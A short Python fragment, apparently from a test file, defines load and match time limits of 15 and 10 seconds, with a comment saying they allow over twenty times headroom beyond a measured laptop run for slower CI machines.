# Bounds from a measured run (load 0.65 s, match 342 ms on an Apple M-series laptop) with
# more than twenty times head room for slower, shared CI machines.
LOAD_BOUND_S = 15.0
MATCH_BOUND_S = 10.0
